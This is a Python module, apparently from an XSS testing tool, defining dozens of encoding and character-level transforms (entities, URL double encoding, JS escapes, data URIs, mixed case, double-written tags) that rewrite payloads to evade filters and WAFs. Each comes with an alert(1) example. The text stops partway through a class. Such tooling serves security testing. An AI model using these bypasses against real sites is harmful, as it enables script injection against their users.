"""Encoding and character-level bypass transforms (>= 40 plugins)."""

from __future__ import annotations

import base64
import re
import urllib.parse

from ._helpers import rewrite_first_tag
from .base import Transform

_ENTITY_RAW = {
    "&": "&#38;",
    "<": "&#60;",
    ">": "&#62;",
    '"': "&#34;",
    "'": "&#39;",
}


def _alternate_case(value: str, *, upper_first: bool = False) -> str:
    out: list[str] = []
    for index, char in enumerate(value):
        if char.isalpha():
            want_upper = (index % 2 == 0) if upper_first else (index % 2 == 1)
            out.append(char.upper() if want_upper else char.lower())
        else:
            out.append(char)
    return "".join(out)


class HtmlDecimalTransform(Transform):
    id = "enc_html_decimal"
    name = "HTML 十进制实体"
    category = "encoding"
    description = "把 & < > \" ' 转成十进制数字实体，绕过针对原始 </> 的关键字过滤。"
    applicable_when = ("filter_close_tag", "filter_entity_encoding", "filter_waf_regex")
    risk_note = "实体在 HTML tokenizer 阶段解码；若过滤器在解码后匹配或处于 JS 字符串内，可能无效。"
    example = "&#60;script&#62;alert(1)&#60;/script&#62;"

    def apply(self, payload: str) -> str:
        return payload.translate(str.maketrans(_ENTITY_RAW))


class HtmlHexTransform(Transform):
    id = "enc_html_hex"
    name = "HTML 十六进制实体"
    category = "encoding"
    description = "把小写十六进制数字实体用于语法字符。"
    applicable_when = ("filter_close_tag", "filter_entity_encoding", "filter_waf_regex")
    risk_note = "与十进制实体相同；大小写与补零形式可绕过长度/正则匹配。"
    example = "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;"

    def apply(self, payload: str) -> str:
        mapping = {
            "&": "&#x26;",
            "<": "&#x3c;",
            ">": "&#x3e;",
            '"': "&#x22;",
            "'": "&#x27;",
        }
        return payload.translate(str.maketrans(mapping))


class HtmlNamedTransform(Transform):
    id = "enc_html_named"
    name = "HTML 命名实体"
    category = "encoding"
    description = "使用 &lt; &gt; &quot; &apos; 等命名实体。"
    applicable_when = ("filter_close_tag", "filter_entity_encoding")
    risk_note = "&apos; 属于 HTML5 命名实体；某些 XML/旧解析器不识别。"
    example = "&lt;script&gt;alert(1)&lt;/script&gt;"

    def apply(self, payload: str) -> str:
        mapping = {"&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&apos;"}
        return payload.translate(str.maketrans(mapping))


class HtmlNoSemiTransform(Transform):
    id = "enc_html_nosemi"
    name = "HTML 实体无分号"
    category = "encoding"
    description = "省略数字实体末尾分号，利用 HTML 解析器对无分号字符引用的容忍。"
    applicable_when = ("filter_semicolon", "filter_entity_encoding", "filter_waf_regex")
    risk_note = "属性值中后跟字母/数字/= 时，历史上可能不还原；数字实体在部分边界会吞入后续数字。"
    example = "&#60script&#62alert(1)&#60/script&#62"

    def apply(self, payload: str) -> str:
        # Drop numeric-reference semicolons first (so chaining after a decimal
        # or padded entity transform works), then encode raw syntax chars.
        out = re.sub(
            r"&#(x[0-9a-fA-F]+|\d+);",
            lambda m: f"&#{m.group(1)}",
            payload,
        )
        mapping = {"<": "&#60", ">": "&#62", '"': "&#34", "'": "&#39"}
        return out.translate(str.maketrans(mapping))


class HtmlEntityPadTransform(Transform):
    id = "enc_html_entity_pad"
    name = "HTML 实体补零"
    category = "encoding"
    description = "把数字实体规范化为前导零形式（十进制 7 位、十六进制 6 位），绕过按长度/精确形态匹配的正则。"
    applicable_when = ("filter_entity_encoding", "filter_waf_regex")
    risk_note = "仅改变实体字面量长度；解码后的字符不变，依赖解码后过滤的规则不受影响。"
    example = "&#0000060;script&#0000062;alert(1)&#0000060;/script&#0000062;"

    def apply(self, payload: str) -> str:
        # Canonicalize existing numeric references first, then pad raw syntax
        # characters without re-encoding the ampersands of existing entities.
        out = re.sub(
            r"&#(\d+);", lambda m: f"&#{int(m.group(1)):07d};", payload
        )
        out = re.sub(
            r"&#[xX]([0-9a-fA-F]+);",
            lambda m: f"&#x{int(m.group(1), 16):06x};",
            out,
        )
        mapping = {
            "<": "&#0000060;",
            ">": "&#0000062;",
            '"': "&#0000034;",
            "'": "&#0000039;",
        }
        return out.translate(str.maketrans(mapping))


class HtmlEntityUpperTransform(Transform):
    id = "enc_html_entity_upper"
    name = "HTML 实体大小写"
    category = "encoding"
    description = "把十六进制实体写成大写 X 与大写十六进制数字。"
    applicable_when = ("filter_entity_encoding", "filter_waf_regex")
    risk_note = "HTML 数字实体的 x 不区分大小写；适合绕过区分大小写的简单正则。"
    example = "&#X3C;script&#X3E;alert(1)&#X3C;/script&#X3E;"

    def apply(self, payload: str) -> str:
        mapping = {
            "&": "&#X26;",
            "<": "&#X3C;",
            ">": "&#X3E;",
            '"': "&#X22;",
            "'": "&#X27;",
        }
        return payload.translate(str.maketrans(mapping))


class ColonEntityTransform(Transform):
    id = "enc_colon_entity"
    name = "冒号实体"
    category = "encoding"
    description = "用 &#58; 替换冒号，绕过 javascript: / data: 协议中的冒号过滤。"
    applicable_when = ("filter_colon", "filter_javascript_scheme", "filter_waf_regex")
    risk_note = "浏览器会在 URL 解析前还原实体；若过滤器先解码再匹配则无效。"
    example = "javascript&#58;alert(1)"

    def apply(self, payload: str) -> str:
        return payload.replace(":", "&#58;")


class NewlineEntityTransform(Transform):
    id = "enc_newline_entity"
    name = "换行实体"
    category = "encoding"
    description = "用 &#10; 替换空格，利用实体解码后的换行作为属性分隔。"
    applicable_when = ("filter_space", "filter_tab_newline", "filter_entity_encoding")
    risk_note = "仅适用于 HTML 属性/标签上下文；JS 字符串中 &#10; 不会被还原为换行。"
    example = "<img&#10;src=x&#10;onerror=alert(1)>"

    def apply(self, payload: str) -> str:
        return payload.replace(" ", "&#10;")


class TabEntityTransform(Transform):
    id = "enc_tab_entity"
    name = "制表符实体"
    category = "encoding"
    description = "用 &#9; 替换空格，实体解码后作为 HTML 空白分隔。"
    applicable_when = ("filter_space", "filter_tab_newline", "filter_entity_encoding")
    risk_note = "与换行实体相同；某些 WAF 会在解码后归一化空白。"
    example = "<img&#9;src=x&#9;onerror=alert(1)>"

    def apply(self, payload: str) -> str:
        return payload.replace(" ", "&#9;")


class SlashEntityTransform(Transform):
    id = "enc_slash_entity"
    name = "斜杠实体"
    category = "encoding"
    description = "用 &#47; 替换斜杠，绕过 / 过滤并保留闭合标签/分隔语义。"
    applicable_when = ("filter_slash", "filter_close_tag", "filter_entity_encoding")
    risk_note = "实体在属性/标签上下文中会还原为 /；JS 正则或注释内语义可能不同。"
    example = "&#60;script&#62;alert(1)&#60;&#47;script&#62;"

    def apply(self, payload: str) -> str:
        return payload.replace("/", "&#47;")


class ParenEntityTransform(Transform):
    id = "enc_paren_entity"
    name = "括号实体"
    category = "encoding"
    description = "用 &#40; 与 &#41; 替换圆括号，绕过 () 过滤。"
    applicable_when = ("filter_parens", "filter_entity_encoding")
    risk_note = "只在 HTML 解析路径中还原；JS 字符串内需先让实体被 HTML 解码，或改用反引号语法。"
    example = "alert&#40;1&#41;"

    def apply(self, payload: str) -> str:
        return payload.replace("(", "&#40;").replace(")", "&#41;")


class UrlSingleTransform(Transform):
    id = "enc_url_single"
    name = "URL 单次编码"
    category = "encoding"
    description = "对参数值做一次 percent-encoding。"
    applicable_when = ("filter_url_encoding", "filter_waf_regex", "filter_attr_encoding")
    risk_note = "需确定服务端/框架解码次数；在已解码的 HTML 上下文中直接使用可能变成普通文本。"
    example = "%3Cscript%3Ealert%281%29%3C%2Fscript%3E"

    def apply(self, payload: str) -> str:
        return urllib.parse.quote(payload, safe="")


class UrlDoubleTransform(Transform):
    id = "enc_url_double"
    name = "URL 双重编码"
    category = "encoding"
    description = "连续两次 percent-encoding，用于存在双重解码链路的参数。"
    applicable_when = ("filter_url_encoding", "filter_waf_regex")
    risk_note = "只有链路确实解码两次才有效；多数现代框架只解码一次。"
    example = "%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E"

    def apply(self, payload: str) -> str:
        once = urllib.parse.quote(payload, safe="")
        return urllib.parse.quote(once, safe="")


class UrlPartialTransform(Transform):
    id = "enc_url_partial"
    name = "URL 部分编码"
    category = "encoding"
    description = "仅编码 < > \" '，其它字符保持原样，绕过只检查部分字符的过滤器。"
    applicable_when = ("filter_url_encoding", "filter_quotes", "filter_close_tag")
    risk_note = "部分编码后仍需目标端解码；否则浏览器看到的是不完整的编码串。"
    example = "%3Cscript%3Ealert(1)%3C/script%3E"

    def apply(self, payload: str) -> str:
        mapping = {"<": "%3C", ">": "%3E", '"': "%22", "'": "%27"}
        return payload.translate(str.maketrans(mapping))


class UrlJavascriptColonTransform(Transform):
    id = "enc_url_javascript_colon"
    name = "URL javascript: 编码"
    category = "encoding"
    description = "编码 javascript: 的冒号与括号，同时保留协议名其余字符。"
    applicable_when = ("filter_url_encoding", "filter_colon", "filter_javascript_scheme")
    risk_note = "浏览器对 URL 中 percent-encoded 字符的解码发生在导航/解析阶段；是否生效取决于 sink。"
    example = "javascript%3Aalert%281%29"

    def apply(self, payload: str) -> str:
        return payload.replace(":", "%3A").replace("(", "%28").replace(")", "%29")


class JsUnicodeTransform(Transform):
    id = "enc_js_unicode"
    name = "JS Unicode 转义"
    category = "encoding"
    description = "把 ASCII 字母转成 \\uXXXX，适合 JS 字符串或 eval-like 文本上下文。"
    applicable_when = ("filter_alert", "filter_script_keyword", "filter_waf_regex", "filter_json_escape")
    context_scope = (
        "js_string_single",
        "js_string_double",
        "js_template_literal",
        "event_handler_attr",
        "dom_sink",
    )
    risk_note = "转义只在 JS 解析层还原；放进 HTML 文本或 URL 属性不会自动解密。"
    example = "\\u0061\\u006c\\u0065\\u0072\\u0074(1)"

    def apply(self, payload: str) -> str:
        return "".join(
            f"\\u{ord(char):04x}" if char.isascii() and char.isalpha() else char
            for char in payload
        )


class JsHexTransform(Transform):
    id = "enc_js_hex"
    name = "JS 十六进制转义"
    category = "encoding"
    description = "把 ASCII 字母转成 \\xNN 形式。"
    applicable_when = ("filter_alert", "filter_script_keyword", "filter_waf_regex", "filter_json_escape")
    context_scope = (
        "js_string_single",
        "js_string_double",
        "js_template_literal",
        "event_handler_attr",
        "dom_sink",
    )
    risk_note = "\\xNN 不是合法 JSON 转义；仅在 JS 解析上下文中有效。"
    example = "\\x61\\x6c\\x65\\x72\\x74(1)"

    def apply(self, payload: str) -> str:
        return "".join(
            f"\\x{ord(char):02x}" if char.isascii() and char.isalpha() else char
            for char in payload
        )


class JsTemplateLiteralTransform(Transform):
    id = "enc_js_template_literal"
    name = "JS 模板插值"
    category = "encoding"
    description = "把表达式包进 ${...}，利用模板字面量插值绕过括号/函数调用限制。"
    applicable_when = ("filter_parens", "filter_backtick", "filter_alert")
    context_scope = ("js_template_literal", "js_string_single", "js_string_double", "event_handler_attr")
    risk_note = "需要外层已经是模板字面量；否则 ${...} 只是普通字符。"
    example = "${alert(1)}"

    def apply(self, payload: str) -> str:
        if payload.startswith("${") and payload.endswith("}"):
            return payload
        return f"${{{payload}}}"


class DataHtmlBase64Transform(Transform):
    id = "enc_data_html_base64"
    name = "Base64 data URI（HTML）"
    category = "encoding"
    description = "把 HTML 片段 Base64 编码为 data:text/html 载体。"
    applicable_when = ("filter_data_scheme", "filter_url_encoding", "tag_blacklist", "filter_waf_regex")
    context_scope = ("url_attribute", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "markdown")
    browser_scope = ("chrome", "firefox", "safari", "edge")
    risk_note = "顶层 data: 导航常受限制；iframe/嵌入场景还受 sandbox、CSP 与 Content-Type 影响。"
    example = "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="

    def apply(self, payload: str) -> str:
        if payload.lower().startswith("data:text/html;base64,"):
            return payload
        encoded = base64.b64encode(payload.encode("utf-8")).decode("ascii")
        return f"data:text/html;base64,{encoded}"


class DataSvgBase64Transform(Transform):
    id = "enc_data_svg_base64"
    name = "Base64 data URI（SVG）"
    category = "encoding"
    description = "把片段包装为 SVG 并 Base64 编码为 data:image/svg+xml 载体。"
    applicable_when = ("filter_data_scheme", "filter_url_encoding", "tag_blacklist", "filter_waf_regex")
    context_scope = ("url_attribute", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "markdown")
    browser_scope = ("chrome", "firefox", "safari", "edge")
    risk_note = "图片上传/嵌入场景需目标允许 SVG；data:image/svg+xml 的脚本能力受浏览器与 CSP/sandbox 限制。"
    example = "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4="

    def apply(self, payload: str) -> str:
        if payload.lower().startswith("data:image/svg+xml;base64,"):
            return payload
        document = payload
        if "<svg" not in payload.lower():
            document = (
                '<svg xmlns="http://www.w3.org/2000/svg">'
                f"{payload}</svg>"
            )
        encoded = base64.b64encode(document.encode("utf-8")).decode("ascii")
        return f"data:image/svg+xml;base64,{encoded}"


_UTF7_CHARS = {"<", ">", '"', "'", "&", ":"}


class Utf7Transform(Transform):
    id = "enc_utf7"
    name = "UTF-7 编码（旧 IE）"
    category = "encoding"
    description = "把部分语法字符编码为 UTF-7 的 Base64 段，例如 < 写作 +ADw-。"
    applicable_when = ("filter_charset_mismatch", "filter_close_tag", "filter_waf_regex")
    browser_scope = ("ie",)
    legacy_only = True
    risk_note = "仅历史 IE/旧编码设置知识提示；现代浏览器通常不自动按 UTF-7 解码，不能直接视为可利用链。"
    example = "+ADw-script+AD4-alert(1)+ADw-/script+AD4-"

    def apply(self, payload: str) -> str:
        def encode_char(char: str) -> str:
            if char in _UTF7_CHARS:
                raw = base64.b64encode(char.encode("utf-16-be")).decode("ascii").rstrip("=")
                return f"+{raw}-"
            return char

        return "".join(encode_char(char) for char in payload)


class Iso8859_1Transform(Transform):
    id = "enc_iso8859_1"
    name = "ISO-8859-1 编码差异"
    category = "encoding"
    description = "按 UTF-8 字节被 Latin-1 解码的差异展示非 ASCII 字符的混淆形态。"
    applicable_when = ("filter_charset_mismatch", "filter_content_type")
    legacy_only = False
    risk_note = "ASCII-only 片段字节不变；只有响应头/文档声明为 ISO-8859-1 且存在非 Latin-1 字符时才有差异，仅知识提示。"
    example = "payload 中的非 ASCII 字节出现 Ã/Â 形态（取决于响应头字符集）"

    def apply(self, payload: str) -> str:
        try:
            payload.encode("latin-1")
        except UnicodeEncodeError:
            return payload.encode("utf-8").decode("latin-1")
        return payload


class Utf16Transform(Transform):
    id = "enc_utf16"
    name = "UTF-16 编码差异"
    category = "encoding"
    description = "以可见字节转义展示 UTF-16LE（含 BOM）的字节序列，供响应字符集场景对照。"
    applicable_when = ("filter_charset_mismatch", "filter_content_type")
    risk_note = "预览是字节转义而非可直接投放文本；仅作字符集/响应头知识提示。"
    example = "\\xff\\xfe<\\x00s\\x00c\\x00..."

    def apply(self, payload: str) -> str:
        raw = b"\xff\xfe" + payload.encode("utf-16-le")
        return "".join(f"\\x{byte:02x}" for byte in raw)


_CSS_ESCAPES = {
    "<": "\\3c ",
    ">": "\\3e ",
    '"': "\\22 ",
    "'": "\\27 ",
    "(": "\\28 ",
    ")": "\\29 ",
    ":": "\\3a ",
    ";": "\\3b ",
    "/": "\\2f ",
    "&": "\\26 ",
}


class CssEscapeTransform(Transform):
    id = "enc_css_escape"
    name = "CSS 转义"
    category = "encoding"
    description = "把语法字符写成 CSS 十六进制转义（带终止空格）。"
    applicable_when = ("filter_css_escape", "filter_attr_encoding", "filter_waf_regex")
    context_scope = ("css_value", "html_attr_double", "html_attr_single", "html_text", "svg")
    risk_note = "CSS 转义只在 CSS 词法层解码；在 HTML 属性中需要先被 style 解析。终止空格可能影响相邻 token。"
    example = "\\3c script\\3e alert\\28 1\\29 \\3c /script\\3e "

    def apply(self, payload: str) -> str:
        return payload.translate(str.maketrans(_CSS_ESCAPES))


class BackslashHexTransform(Transform):
    id = "enc_backslash_hex"
    name = "反斜杠十六进制转义"
    category = "encoding"
    description = "用 \\x3c 等 JS 风格转义替换语法字符，面向混合解析上下文。"
    applicable_when = ("filter_close_tag", "filter_quotes", "filter_alert", "filter_waf_regex")
    context_scope = ("js_string_single", "js_string_double", "js_template_literal", "event_handler_attr", "dom_sink", "json_value")
    risk_note = "\\xNN 只在 JS/部分模板引擎中还原；HTML 解析器不会把 \\x3c 当标签。"
    example = "\\x3cscript\\x3ealert(1)\\x3c/script\\x3e"

    def apply(self, payload: str) -> str:
        mapping = {
            "<": "\\x3c",
            ">": "\\x3e",
            '"': "\\x22",
            "'": "\\x27",
            "(": "\\x28",
            ")": "\\x29",
        }
        return payload.translate(str.maketrans(mapping))


class ZeroWidthTransform(Transform):
    id = "enc_zero_width"
    name = "零宽字符插入"
    category = "encoding"
    description = "在字符之间插入零宽字符（U+200B/200C/200D/FEFF），干扰连续关键字匹配。"
    applicable_when = ("filter_script_keyword", "filter_on_keyword", "filter_alert", "filter_waf_regex")
    risk_note = "浏览器通常不会忽略标签名/关键字中的零宽字符，可能同时破坏语法；只对朴素字符串匹配有意义。"
    example = "<\\u200bscript>\\u200calert\\u200d(1)"

    def apply(self, payload: str) -> str:
        breakers = ("\u200b", "\u200c", "\u200d", "\ufeff")
        out: list[str] = []
        for index, char in enumerate(payload):
            out.append(char)
            if index < len(payload) - 1:
                out.append(breakers[index % len(breakers)])
        return "".join(out)


class ControlCharTransform(Transform):
    id = "enc_control_char"
    name = "控制字符插入"
    category = "encoding"
    description = "在字符间插入解码器可能丢弃的控制字符，供解析差异/WAF 假设对照。"
    applicable_when = ("filter_waf_regex", "filter_charset_mismatch")
    risk_note = "控制字符在 HTML/JS 中大多会被替换或报错，通常不能形成有效语法；仅作解析差异知识提示。"
    example = "<\\x01script\\x02>alert(1)"

    def apply(self, payload: str) -> str:
        control = ("\x01", "\x02", "\x1f")
        out: list[str] = []
        for index, char in enumerate(payload):
            out.append(char)
            if index < len(payload) - 1:
                out.append(control[index % len(control)])
        return "".join(out)


_FULLWIDTH = {
    "<": "\uff1c",
    ">": "\uff1e",
    '"': "\uff02",
    "'": "\uff07",
    "(": "\uff08",
    ")": "\uff09",
    ":": "\uff1a",
    "/": "\uff0f",
}


class FullwidthTransform(Transform):
    id = "enc_fullwidth"
    name = "全角字符"
    category = "encoding"
    description = "把 ASCII 语法字符替换成视觉相近的全角字符，测试过滤器的归一化缺失。"
    applicable_when = ("filter_waf_regex", "filter_charset_mismatch")
    risk_note = "浏览器不会把全角字符当作 ASCII 标签语法；只有目标链路做 NFKC/全半角归一化时才可能有效。"
    example = "＜script＞alert(1)＜/script＞"

    def apply(self, payload: str) -> str:
        return payload.translate(str.maketrans(_FULLWIDTH))


class DoubleWriteTagTransform(Transform):
    id = "enc_double_write_tag"
    name = "双写标签"
    category = "encoding"
    description = "把 script 开闭标签写成重叠的双写形式，针对只删除一次标签的朴素过滤器。"
    applicable_when = ("filter_script_keyword", "filter_close_tag", "filter_waf_regex", "tag_blacklist")
    risk_note = "只对单次、非递归的去标签实现有意义；浏览器看到的是畸形标签，通常需要过滤器先删掉内部标签。"
    example = "<scr<script>ipt>alert(1)</scr</script>ipt>"

    def apply(self, payload: str) -> str:
        out = re.sub(r"(?i)<script", "<scr<script>ipt", payload)
        return re.sub(r"(?i)</script", "</scr</script>ipt", out)


class DoubleWriteProtocolTransform(Transform):
    id = "enc_double_write_protocol"
    name = "双写协议"
    category = "encoding"
    description = "把 javascript: 写成 ja+javascript:+vascript: 的重叠形式。"
    applicable_when = ("filter_javascript_scheme", "filter_waf_regex")
    risk_note = "仅针对删除一次关键字（非递归）的实现；浏览器 URL 解析器的容忍度需实测。"
    example = "jajavascript:vascript:alert(1)"

    def apply(self, payload: str) -> str:
        return re.sub(
            r"(?i)(javascript\s*:)",
            lambda m: f"ja{m.group(1)}vascript:",
            payload,
        )


class MixedCaseProtocolTransform(Transform):
    id = "enc_mixed_case_protocol"
    name = "大小写混合协议"
    category = "encoding"
    description = "把 javascript: 写成 JaVaScRiPt: 以绕过区分大小写的协议匹配。"
    applicable_when = ("filter_javascript_scheme", "filter_colon", "filter_waf_regex")
    risk_note = "URL scheme 大小写不敏感，通常有效；但某些过滤器会先 lower() 归一化。"
    example = "JaVaScRiPt:alert(1)"

    def apply(self, payload: str) -> str:
        return re.sub(
            r"(?i)javascript(?=\s*:)",
            lambda m: _alternate_case("javascript", upper_first=True),
            payload,
        )


class MixedCaseTagTransform(Transform):
    id = "enc_mixed_case_tag"
    name = "大小写混合标签"
    category = "encoding"
    description = "把标签名改成大小写交替，绕过区分大小写的标签黑名单。"
    applicable_when = ("filter_script_keyword", "tag_blacklist", "filter_waf_regex")
    risk_note = "HTML 标签名大小写不敏感，通常有效；XML/SVG 大小写敏感场景需谨慎。"
    example = "<ScRiPt>alert(1)</ScRiPt>"

    def apply(self, payload: str) -> str:
        return re.sub(
            r"<(/?)([A-Za-z][A-Za-z0-9:-]*)",
            lambda m: f"<{m.group(1)}{_alternate_case(m.group(2), upper_first=True)}",
            payload,
        )


class MixedCaseEventTransform(Transform):
    id = "enc_mixed_case_event"
    name = "大小写混合事件名"
    category = "encoding"
    description = "把 onerror/onload 等事件属性名改成大小写交替。"
    applicable_when = ("filter_on_keyword", "filter_event_handlers", "filter_waf_regex")
    risk_note = "HTML 属性名大小写不敏感；在 SVG/XML 或字符串匹配中需确认解析模式。"
    example = "oNeRrOr=alert(1)"

    def apply(self, payload: str) -> str:
        return re.sub(
            r"(?i)(?<![\w-])(on[a-z]+)(\s*=)",
            lambda m: _alternate_case(m.group(1).lower()) + m.group(2),
            payload,
        )


class SpaceSlashTransform(Transform):
    id = "enc_space_slash"
    name = "空格替换为 /"
    category = "encoding"
    description = "用 / 替代空格，适用于属性之间只需要分隔符的 HTML 场景。"
    applicable_when = ("filter_space", "filter_tab_newline", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "xml", "dom_sink", "event_handler_attr", "iframe_srcdoc")
    risk_note = "HTML 解析器把 / 当自闭合标记/分隔，效果依标签与位置；在 JS 代码内容中会改变语义。"
    example = "<img/src=x/onerror=alert(1)>"

    def apply(self, payload: str) -> str:
        return payload.replace(" ", "/")


class SpaceTabTransform(Transform):
    id = "enc_space_tab"
    name = "空格替换为 Tab"
    category = "encoding"
    description = "用制表符替换空格，绕过只过滤 ASCII 空格的规则。"
    applicable_when = ("filter_space", "filter_tab_newline", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "xml", "dom_sink", "event_handler_attr", "iframe_srcdoc")
    risk_note = "HTML 把 Tab 视为空白；某些过滤器/渲染器会提前归一化。"
    example = "<img\tsrc=x\tonerror=alert(1)>"

    def apply(self, payload: str) -> str:
        return payload.replace(" ", "\t")


class SpaceNewlineTransform(Transform):
    id = "enc_space_newline"
    name = "空格替换为换行"
    category = "encoding"
    description = "用 LF 替换空格。"
    applicable_when = ("filter_space", "filter_tab_newline", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "xml", "dom_sink", "event_handler_attr", "iframe_srcdoc")
    risk_note = "属性名前的换行通常合法；某些日志/请求行会被裁剪。"
    example = "<img\nsrc=x\nonerror=alert(1)>"

    def apply(self, payload: str) -> str:
        return payload.replace(" ", "\n")


class SpaceCrTransform(Transform):
    id = "enc_space_cr"
    name = "空格替换为回车"
    category = "encoding"
    description = "用 CR 替换空格，利用 HTML 空白定义。"
    applicable_when = ("filter_space", "filter_tab_newline", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "xml", "dom_sink", "event_handler_attr", "iframe_srcdoc")
    risk_note = "裸 CR 在 HTTP/代理链中可能被归一化或截断。"
    example = "<img\rsrc=x\ronerror=alert(1)>"

    def apply(self, payload: str) -> str:
        return payload.replace(" ", "\r")


class SpaceFfTransform(Transform):
    id = "enc_space_ff"
    name = "空格替换为换页"
    category = "encoding"
    description = "用换页符 (FF) 替换空格，利用 HTML 空白定义。"
    applicable_when = ("filter_space", "filter_tab_newline", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "xml", "dom_sink", "event_handler_attr", "iframe_srcdoc")
    risk_note = "部分 WAF/代理不把 FF 当分隔符，部分浏览器/表单编码会归一化。"
    example = "<img\fsrc=x\fonerror=alert(1)>"

    def apply(self, payload: str) -> str:
        return payload.replace(" ", "\f")


class SpaceCommentTransform(Transform):
    id = "enc_space_comment"
    name = "空格替换为 /**/"
    category = "encoding"
    description = "用 JS 块注释 /**/ 替代空格，主要面向 JS/事件处理器上下文。"
    applicable_when = ("filter_space", "filter_tab_newline", "filter_waf_regex")
    context_scope = ("js_string_single", "js_string_double", "js_template_literal", "event_handler_attr", "dom_sink", "html_text")
    risk_note = "HTML 标签内部 /**/ 不是合法空白，会改变标签结构；仅在 JS 词法上下文中可作为分隔。"
    example = "<img/**/src=x/**/onerror=alert(1)>"

    def apply(self, payload: str) -> str:
        return payload.replace(" ", "/**/")


class CommentInsertTransform(Transform):
    id = "enc_comment_insert"
    name = "注释插入"
    category = "encoding"
    description = "在 javascript 与 alert 等关键字中间插入 HTML 注释，破坏连续匹配。"
    applicable_when = ("filter_javascript_scheme", "filter_alert", "filter_waf_regex")
    risk_note = "注释在 JS 表达式/关键字内部通常破坏语法；只在过滤器先去除注释且解析器容忍的场景有意义。"
    example = "java<!---->script:ale<!-- -->rt(1)"

    def apply(self, payload: str) -> str:
        out = re.sub(r"(?i)javascript", "java<!---->script", payload)
        return re.sub(r"(?i)alert", "ale<!-- -->rt", out)


class NullByteInsertTransform(Transform):
    id = "enc_null_byte_insert"
    name = "空字节插入"
    category = "encoding"
    description = "在 script 关键字中插入 %00，针对吞掉空字节的 WAF/解码器差异。"
    applicable_when = ("filter_script_keyword", "filter_waf_regex", "filter_charset_mismatch")
    risk_note = "浏览器常把 NUL 替换为 U+FFFD 或截断，标签可能失效；仅在 URL/特定解码链中作为知识提示。"
    example = "<scr%00ipt>alert(1)</scr%00ipt>"

    def apply(self, payload: str) -> str:
        return re.sub(r"(?i)script", "scr%00ipt", payload)


class SemicolonEntityTransform(Transform):
    id = "enc_semicolon_entity"
    name = "分号替换为实体"
    category = "encoding"
    description = "把分号替换为 &#59;，适用于需要分号的上下文/过滤器。"
    applicable_when = ("filter_semicolon", "filter_entity_encoding")
    risk_note = "实体本身需要分号才会在所有位置还原；若目标同时删除分号，可能无法成立。"
    example = "&#60;script&#62;alert(1)&#60;&#47;script&#62;"

    def apply(self, payload: str) -> str:
        return payload.replace(";", "&#59;")


class QuoteStripTransform(Transform):
    id = "enc_quote_strip"
    name = "引号移除（无引号属性）"
    category = "encoding"
    description = "把带引号的属性值改为无引号形式；若没有标签则把引号实体化。"
    applicable_when = ("filter_quotes", "filter_double_quote", "filter_single_quote", "filter_attr_encoding")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "xml", "dom_sink", "event_handler_attr", "iframe_srcdoc")
    risk_note = "无引号属性不能包含空白、引号、=、<、>；含空格的 JS 代码会截断属性。"
    example = '<img src=x onerror=alert(1)>'

    def apply(self, payload: str) -> str:
        rewritten = rewrite_first_tag(payload, attr_style="unquoted")
        if rewritten != payload:
            return rewritten
        return payload.replace('"', "&quot;").replace("'", "&#39;")


class BacktickQuoteTransform(Transform):
    id = "enc_backtick_quote"
    name = "属性引号变体（反引号）"
    category = "encoding"
    description = "把属性值引号换成反引号，作为历史/异常解析器差异知识提示。"
    applicable_when = ("filter_quotes", "filter_double_quote", "filter_single_quote")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "dom_sink", "event_handler_attr")
    risk_note = "现代 HTML5 解析器不接受反引号作为属性定界符；主要见于旧 IE/特定解析差异，不能当作通用绕过。"
    example = "<img src=`x` onerror=`alert(1)`>"

    def apply(self, payload: str) -> str:
        rewritten = rewrite_first_tag(payload, attr_style="backtick")
        if rewritten != payload:
            return rewritten
        return payload.replace('"', "`").replace("'", "`")


class ParenTemplateTransform(Transform):
    id = "enc_paren_template"
    name = "括号替换为模板字面量"
    category = "encoding"
    description = "把 fn(arg) 调用改写成 fn`${arg}` 形式，避开圆括号过滤。"
    applicable_when = ("filter_parens", "filter_backtick", "filter_comma")
    context_scope = ("js_string_single", "js_string_double", "js_template_literal", "event_handler_attr", "dom_sink", "html_text")
    risk_note = "标签模板调用的参数语义与普通函数调用不同；仅作语法骨架，实际行为需在目标环境验证。"
    example = "alert`${1}`"

    def apply(self, payload: str) -> str:
        def replace(match: re.Match[str]) -> str:
            return f"{match.group(1)}`${{{match.group(2)}}}`"

        return re.sub(
            r"([A-Za-z_$][A-Za-z0-9_$]*)\(([^()]*)\)",
            replace,
            payload,
        )


class BacktickCallTransform(Transform):
    id = "enc_backtick_call"
    name = "反引号调用"
    category = "encoding"
    description = "把 fn(arg) 调用改成 fn`arg` 标签模板调用，移除圆括号。"
    applicable_when = ("filter_parens", "filter_backtick", "filter_comma", "filter_alert")
    context_scope = ("js_string_single", "js_string_double", "js_template_literal", "event_handler_attr", "dom_sink", "html_text")
    risk_note = "标签模板调用不会以普通函数参数方式执行；alert 等函数会接收字符串数组而非原参数，需按实际函数验证。"
    example = "alert`1`"

    def apply(self, payload: str) -> str:
        def replace(match: re.Match[str]) -> str:
            return f"{match.group(1)}`{match.group(2)}`"

        return re.sub(
            r"([A-Za-z_$][A-Za-z0-9_$]*)\(([^()]*)\)",
            replace,
            payload,
        )


class EvalCommaTransform(Transform):
    id = "enc_eval_comma"
    name = "eval 占位（逗号/括号规避）"
    category = "encoding"
    description = "把表达式作为 eval 字符串参数包裹，作为 eval 占位骨架。"
    applicable_when = ("filter_parens", "filter_comma", "filter_alert")
